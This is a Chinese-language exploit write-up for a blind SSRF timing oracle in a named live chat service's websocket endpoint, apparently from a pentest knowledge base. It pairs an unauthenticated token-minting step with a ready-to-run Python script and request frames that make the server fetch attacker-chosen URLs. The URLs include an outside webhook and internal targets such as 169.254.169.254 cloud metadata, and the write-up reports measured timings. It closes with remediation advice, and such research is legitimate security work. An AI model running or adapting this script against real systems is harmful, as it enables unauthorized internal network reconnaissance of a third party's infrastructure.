# t1chat 客服 /infra/ws 聊天 image.data.url 服务端取图 → 盲 SSRF 时序预言机

## 一句话

客服后端对聊天消息里 `content[].type=image` 的 `data.url` **无白名单地做服务端 HTTP 拉取**，
且拉取**同步阻塞**在消息处理链路上。用一枚免鉴权签出的客服 token 连 `/infra/ws` 就能触发：
既能用外部 webhook 拿到 OOB 证据（UA=`Java/17.0.2`），也能把响应延迟/丢包转换成可量化的
首帧时延，从而当**内网时序预言机**用（只能判可达/不可达，读不到正文）。

## 前置条件

1. 一枚客服会话 token。同产品可用**免鉴权** `POST /admin-api/h5/oauth2/generateChatUrl`
   为任意 userId（存在与否都行）现签，见知识库条目
   `t1chat-admin-api-generatechaturl-unauth-any-userid-token-for`。
   —— 不需要登录客服工作台，不需要任何 Cookie / Authorization。
2. 该 token 对应的 `platform_tag`（同一响应 `data` 的 querystring 里就有）。
3. 一个可控外部 HTTP 端点（webhook.site 一类的 token 最好，因为能把**响应延迟**设成 5s）。
4. `pip install websocket-client`。**必须禁用本机代理**：本地 DNS 常为 fake-IP，
   `websocket-client` 会读 `http_proxy/https_proxy` 环境变量，不关掉时延与 OOB 结论全废。

## 复现（可直接跑）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
t1chat /infra/ws 聊天 image.data.url 服务端取图 —— 盲 SSRF 时序预言机
用法：
  python t1chat_image_ssrf_oracle.py --token <TOKEN> --platform-tag <TAG> \
      --url 'https://<webhook>/probe.png' --repeat 3

  # 同步阻塞证明：先把 webhook token 的响应延迟设 5s（webhook.site）
  #   curl -X PUT https://webhook.site/token/<tid> -H 'Content-Type: application/json' -d '{"timeout":5}'
  python t1chat_image_ssrf_oracle.py --token <> --platform-tag <> --url 'https://<webhook>/t5.png'

  # 内网对照组（每发间隔 >=3.5s，本环境 3.5s 内连发会丢帧）
  python t1chat_image_ssrf_oracle.py --token <> --platform-tag <> --url 'http://127.0.0.1:1/' --repeat 2
  python t1chat_image_ssrf_oracle.py --token <> --platform-tag <> --url 'http://10.255.255.1/' --repeat 1
  python t1chat_image_ssrf_oracle.py --token <> --platform-tag <> --url 'http://169.254.169.254/latest/meta-data/' --repeat 2
"""
import argparse, json, os, sys, time, uuid, urllib.parse

# 关掉一切代理：websocket-client 会读这些环境变量
for k in ("http_proxy", "https_proxy", "all_proxy", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY"):
    os.environ.pop(k, None)
os.environ["NO_PROXY"] = "*"
os.environ["no_proxy"] = "*"

import websocket  # pip install websocket-client


def build_frame(url, session_id):
    return {
        "role": "user",
        "content": [{"type": "image",
                     "data": {"url": url, "order_id": "", "utr": ""}}],
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime()),
        "messageId": str(uuid.uuid4()),
        "sessionId": session_id,
    }


def measure(token, platform_tag, url, hard_timeout=30.0):
    """返回 (首帧时延秒, 首帧原文)；未收到任何回帧返回 (None, 原因)。"""
    q = urllib.parse.urlencode({"token": token, "type": 0, "language": "en",
                                "platform_tag": platform_tag, "connect": 1})
    ws_url = f"wss://chat.t1chat.com/infra/ws?{q}"
    ws = websocket.create_connection(ws_url, timeout=hard_timeout,
                                     http_proxy_host=None)
    frame = build_frame(url, str(uuid.uuid4()))
    t0 = time.time()
    ws.send(json.dumps(frame, separators=(",", ":")))
    try:
        while True:
            raw = ws.recv()                      # 阻塞等首个回帧
            elapsed = time.time() - t0
            try:
                obj = json.loads(raw)
            except Exception:
                continue
            if str(obj.get("role", "")).lower() == "assistant":
                return elapsed, raw[:400]
            if elapsed > hard_timeout:
                return None, raw[:200] if raw else None
    except Exception as e:                       # 超时/连接被丢
        return None, f"<no frame: {type(e).__name__}: {e}>"
    finally:
        try:
            ws.close()
        except Exception:
            pass


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--token", required=True)
    ap.add_argument("--platform-tag", required=True)
    ap.add_argument("--url", required=True, help="要服务端拉取的 URL（图片后缀更稳）")
    ap.add_argument("--repeat", type=int, default=1)
    ap.add_argument("--interval", type=float, default=3.5)
    ap.add_argument("--timeout", type=float, default=30.0)
    a = ap.parse_args()
    for i in range(a.repeat):
        el, info = measure(a.token, a.platform_tag, a.url, a.timeout)
        print("[%d/%d] url=%s\n    first_assistant_frame=%s  %s"
              % (i + 1, a.repeat, a.url,
                 ("%.3fs" % el) if el else "NONE", info))
        if i + 1 < a.repeat:
            time.sleep(a.interval)
```

## 请求帧（原样）

```
WS  wss://chat.t1chat.com/infra/ws?token=<TOKEN>&type=0&language=en&platform_tag=<TAG>&connect=1

SEND
{"role":"user","content":[{"type":"image","data":{"url":"<URL>","order_id":"","utr":""}}],
 "timestamp":"<ISO8601>","messageId":"<uuid>","sessionId":"<uuid>"}
```

## 判据（三组齐了才算成立）

| # | 动作 | 观测 | 结论 |
|---|---|---|---|
| 1 | 发 `url=https://<自建 webhook>/xxx.png` | webhook 侧收到真实 GET，`UA=Java/17.0.2`，来源 IP 属于目标出网段（本次为 AWS ap-south-1 的 65.2.122.15 / 3.7.68.50） | 服务端真的去拉了用户可控 URL ⇒ SSRF 成立（且不是浏览器/前端拉的） |
| 2 | 同法发 `url=https://<webhook>/t5.png`，该 webhook token 先 `PUT {"timeout":5}` 让响应拖 5s | `SEND → 首个 assistant 帧` 时延从基线 **0.663s → 6.791s** | 取图**同步阻塞**在消息处理链路上 ⇒ 可用时延做预言机 |
| 3 | 对照：`http://127.0.0.1:1/` vs `http://10.255.255.1/` vs `http://169.254.169.254/latest/meta-data/` | 0.769s / **25s 窗口零回帧** / **0.254s** | 能区分"被丢弃（黑洞）"与"有即时响应"，故 169.254.169.254 可达 |

本次实测读数（同环境基线，可作参考值）：

```
无取图正常消息               0.663s
webhook timeout=0 (.png)    0.663s
webhook timeout=5 (.png)    6.791s
127.0.0.1:1                 0.769s   （即时 RST，说明链路通）
10.255.255.1                无回帧（25s 内）
169.254.169.254/latest/meta-data/   0.254s
127.0.0.1:22/80/8080/8081/9000/2375  0.235~0.260s
```

## 边界（必须写进报告，别再往下试）

- 服务端**只把用户 URL 原样落库**，不重托管、不回传抓取到的内容 ⇒ **没有回读通道**。
- 静态审查确认 OCR 族端点（`ocrFile` / `ocrPdf` / `ocrIndianId` / `ocrIndianBank`）只收 multipart 文件上传，
  `checkImage` 是空转 ⇒ **全站不存在"拉 URL 并回显解析结果"的端点**。
- 因此本例**取不到 IMDS 正文、取不到 AWS 临时凭据**，只能输出"可达 / 不可达 / 是否被丢弃"。
- 0.2x 秒的快速返回 **不能** 判端口开放：ECONNREFUSED(RST) 与 SYN-ACK(200) 都很快，二者不可区分
  （同知识库 `ssrf-判据三陷阱-外层码-目标状态-icon-非空-端口开放-快速返回-存活`）。

## 失败时的常见原因

1. **首帧一直是 0.6~0.7s 且 webhook 无命中**：URL 没被取。优先换带图片后缀的地址（`.png` / `.jpg`），
   确认是公网可达的 https；有的部署会因 `Content-Type` 不是图片而跳过（本次未强制，但换后缀成本最低）。
2. **webhook 有命中但时延不变**：说明该部署改成了异步取图 —— 此时 SSRF 仍成立（OOB 已证），
   但时序预言机不可用，别再拿时延下内网结论。
3. **完全收不到 assistant 帧**：token 失效 / `platform_tag` 与 token 不匹配 / WS 被限流。
   本环境在 **3.5s 内连发会丢帧**，每发之间至少 sleep 3.5s，必要时换新 token。
4. **时延数字抖动大**：本机代理或 fake-IP 在起作用。必须 `--noproxy "*"`、清空 `*_proxy` 环境变量。
5. **把"快"当"开"**：见上，快 ≠ 端口开放；只有"零回帧"这个信号比较硬。

## 影响与修复

- 服务端对用户可控 URL 无白名单、无内网/RFC1918/link-local 过滤、无协议限制，且同步阻塞 ⇒
  内网端口/主机探测（时序侧信道）、对云元数据端点的可达性确认；若目标后续加入任何"取图后回显/转码/缩略图"
  逻辑，立即升级为可读取 IMDS 凭据的高危 SSRF。
- 修复：URL 白名单（仅自家对象存储域名）+ 解析后校验目的 IP 不在私网/回环/link-local + 禁止跟随 302
  + 取图改异步（不占用消息处理链路）+ 限制响应大小与超时（如 3s）。